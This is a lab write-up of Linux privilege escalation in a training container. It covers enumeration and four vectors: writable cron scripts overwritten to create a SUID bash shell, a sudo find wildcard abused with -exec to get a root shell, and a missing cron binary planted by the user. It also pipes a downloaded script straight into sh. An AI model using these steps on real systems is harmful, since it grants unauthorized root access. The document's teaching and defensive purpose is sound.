# Lab 6 - Linux Privilege Escalation

## Phase 0 — Foothold and Enumeration

I connected to the assigned container as bthomas over SSH using port 10001, which maps to container ws-01 in the shared lab environment. The first two commands I ran were id and sudo -l together using a semicolon so they executed back to back without needing two separate prompts.

```bash
ssh -p 10001 bthomas@192.168.3.205
id; sudo -l
```

The id command confirmed I was running as uid=1001(bthomas), an ordinary unprivileged user. The groups field showed membership in the lab group (gid=1011), which matters because the V2 sudoers rule is granted to that group specifically. The sudo -l output immediately flagged V2 — a NOPASSWD rule for /usr/bin/find /opt/lab/tools/* was already visible before I ran any automated tooling.

I then ran linpeas to automate a broad sweep of common misconfigurations. The curl -sL flag combination downloads silently (-s suppresses the progress meter) and follows redirects (-L) since GitHub serves a redirect before the actual file. The pipe sends the downloaded script directly into sh for execution without saving it to disk first.

```bash
curl -sL https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh
```

<img width="1302" height="697" alt="Screenshot 2026-10-13 091846" src="https://github.com/user-attachments/assets/0447d437-3cf2-41e9-970a-850ac4a6321c" />


I then confirmed every finding manually. Manual enumeration is the habit that matters — automated tools point, you verify by hand.

The first manual command searches the entire filesystem for regular files with the SUID bit set. The -perm -4000 flag means "the SUID bit is included in the permissions", -type f limits results to regular files, and 2>/dev/null silences the permission denied errors that flood the screen for system directories bthomas cannot read.

```bash
find / -perm -4000 -type f 2>/dev/null
```

Stock SUID binaries like /usr/bin/sudo, /usr/bin/su, and /usr/bin/mount showed up as expected. The anomaly was /opt/lab/bin/python3 — a full Python interpreter with the SUID bit set outside any standard system path, which is the V7 finding.

```bash
/usr/bin/ls -la /etc/cron.d/
```

```bash
grep -R "" /etc/cron.d/ 2>/dev/null
```

The ls listed the scheduler's job files with full permission details. The grep with an empty pattern and -R for recursive prints every line from every file in the directory, giving a quick view of which scripts root is running on a schedule. This revealed three lab cron entries: lab-backup running /opt/lab/bin/backup.sh every 5 minutes (V1), lab-rotate running /opt/lab/scripts/rotate.sh every 5 minutes (V3), and lab-agent trying to run /opt/lab/bin/agent every 5 minutes (V4).

```bash
find /opt /usr/local /etc -writable -type d 2>/dev/null
```

```bash
find /opt /etc -writable -type f 2>/dev/null
```

The first find searched those three directory trees for directories I could write to (-type d, -writable). It returned /opt/lab/bin and /etc/update-motd.d, both mode 0777. The second find did the same for regular files and returned /opt/lab/scripts/rotate.sh, /opt/lab/bin/backup.sh, /opt/lab/bin/ls, /opt/lab/bin/agent, and /etc/update-motd.d/99-lab-pwn.

```bash
cat /etc/profile.d/lab-path.sh
```

Files in /etc/profile.d/ run automatically at every login shell and shape the environment for that session. This one contained export PATH="/opt/lab/bin:$PATH", which prepends the world-writable /opt/lab/bin to the front of the PATH for every login including root's. That is the V5 finding.

<img width="911" height="240" alt="Screenshot 2026-10-13 091851" src="https://github.com/user-attachments/assets/23c3b06e-9696-44b0-9ce3-73ff8e2b5fb9" />
<img width="1264" height="640" alt="Screenshot 2026-10-13 091835" src="https://github.com/user-attachments/assets/6af1a6fb-2f95-4bd6-a111-0e472c2912ba" />


The full picture after enumeration was seven deployed vectors across three categories: scripts and binaries root executes on a schedule that I can modify or create (V1, V3, V4), a sudo rule that is supposed to be restrictive but isn't (V2), and environment and login hooks that run as root and live in places I can write to (V5, V6, V7).

---

## V1 — Writable Directory and Root Cron

The root cause here is that /opt/lab/bin is mode 0777, meaning any account on the system can create, modify, or delete files inside it. Root runs /opt/lab/bin/backup.sh on a fixed schedule via /etc/cron.d/lab-backup. The cron schedule and the owner are both set by root and are not the problem — the problem is that what the script actually does is controlled by whoever last wrote to it.

```bash
cat /etc/cron.d/lab-backup
/usr/bin/ls -la /opt/lab/bin/
```

I confirmed the cron entry shows */5 * * * * root /opt/lab/bin/backup.sh, meaning root executes that script at every 5-minute boundary. The ls confirmed the directory is drwxrwxrwx and backup.sh itself is -rwxrwxrwx, so I can rewrite it directly.

I used a heredoc to overwrite the script. The cat > file <<'EOF' pattern replaces the entire file with whatever is typed between the EOF markers. The single quotes around 'EOF' are important — they stop the shell from expanding $ variables inside the payload before it gets written to the file.

```bash
cat > /opt/lab/bin/backup.sh << 'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell && chmod u+s /tmp/rootshell
EOF
```

The payload copies the system bash binary to /tmp/rootshell and then sets the SUID bit on that copy with chmod u+s. Because the script runs as root, the copy ends up owned by root with SUID set, meaning any user who runs it gets root's effective uid. The && between the two commands means chmod only runs if cp succeeded.

I waited for the next 5-minute cron boundary, confirmed rootshell appeared with ls, then ran it with -p to keep the elevated euid instead of dropping back to bthomas.

```bash
/tmp/rootshell -p
ss -plunt
```

The -p flag on bash tells it to preserve the effective uid it was started with. Without it, bash detects that the real uid and effective uid don't match and drops privileges silently, returning you to bthomas. The ss -plunt command lists open network sockets with process names, confirming the shell is running as root.

<img width="1223" height="196" alt="Screenshot 2026-10-13 092241" src="https://github.com/user-attachments/assets/51bede3c-f197-46e8-b023-4ea1e2d91edc" />


The fix is straightforward: root-run scripts must be owned by root and set to 0755 so only root can modify them. World-writable directories have no place anywhere near anything root executes on a schedule.

---

## V2 — sudo NOPASSWD Wildcard (find)

The sudoers rule in /etc/sudoers.d/lab-find reads:

%lab ALL=(ALL) NOPASSWD: /usr/bin/find /opt/lab/tools/*

The intent appears to be restricting bthomas to running find only inside /opt/lab/tools/. The flaw is the trailing wildcard — it matches any string, including additional flags. The find binary has an -exec option that runs an arbitrary command for each result it finds. Combining those two facts means this "restricted" rule actually permits running any command as root with no password.

```bash
sudo find /opt/lab/tools/ -exec /bin/bash -p \;
id
```

sudo runs find as root since the rule allows it. The -exec /bin/bash -p \; tells find to execute /bin/bash -p for every item it finds. The \; is the terminator for the -exec expression — the backslash escapes the semicolon so the shell passes it to find rather than treating it as a command separator. The resulting shell opens with euid=0 immediately, no waiting required.

<img width="659" height="114" alt="Screenshot 2026-10-13 092327" src="https://github.com/user-attachments/assets/35774ca3-907f-42df-9fa5-2fe345e4a90e" />

The correct fix is to never use wildcards in sudoers command definitions. The rule should specify an exact binary with exact arguments, or point to a reviewed wrapper script that performs only the one specific thing users actually need.

---

## V3 — World-Writable Cron Script

This is V1's vulnerability without the extra layer. In V1 the directory was world-writable, which let me overwrite a script inside it. Here the directory is not the issue — the script file itself is mode 0777. Root runs /opt/lab/scripts/rotate.sh every 5 minutes via /etc/cron.d/lab-rotate, and because the file is world-writable I can replace its contents directly.

```bash
cat > /opt/lab/scripts/rotate.sh << 'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell && chmod u+s /tmp/rootshell
EOF
```

Because the file already exists and is executable, I only need to overwrite its contents. No chmod is needed here — the existing execute bit stays in place after a content rewrite with cat >.

```bash
/tmp/rootshell -p
id
```

<img width="782" height="202" alt="Screenshot 2026-10-13 094226" src="https://github.com/user-attachments/assets/b6472891-a771-4763-875b-1a636a99bad7" />


The key lesson from this vector is that the permissions on the file matter as much as the permissions on its directory. A root-executed script set to 0777 is an open invitation regardless of where it lives. Root-run scripts should be 0755, owned by root, and audited regularly.

---

## V4 — Missing Binary

/etc/cron.d/lab-agent schedules root to run /opt/lab/bin/agent every 5 minutes. That file does not exist. Because /opt/lab/bin is world-writable (0777) I can create the missing binary myself. Cron has no mechanism to verify who created a file or when — it simply runs whatever is at the path it was told to run, as the user specified in the job definition.

```bash
cat > /opt/lab/bin/agent << 'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell && chmod u+s /tmp/rootshell
EOF
chmod +x /opt/lab/bin/agent
```

Unlike V3 where the file already had its execute bit, this file is brand new and starts with no execute permissions. The chmod +x is required — cron will not run a non-executable file. The heredoc creates the file and the separate chmod makes it runnable.

```bash
/tmp/rootshell -p
id
```
<img width="443" height="78" alt="Screenshot 2026-10-13 092521" src="https://github.com/user-attachments/assets/9ecc1455-20ea-4b60-a153-8b13b1ab9a33" />

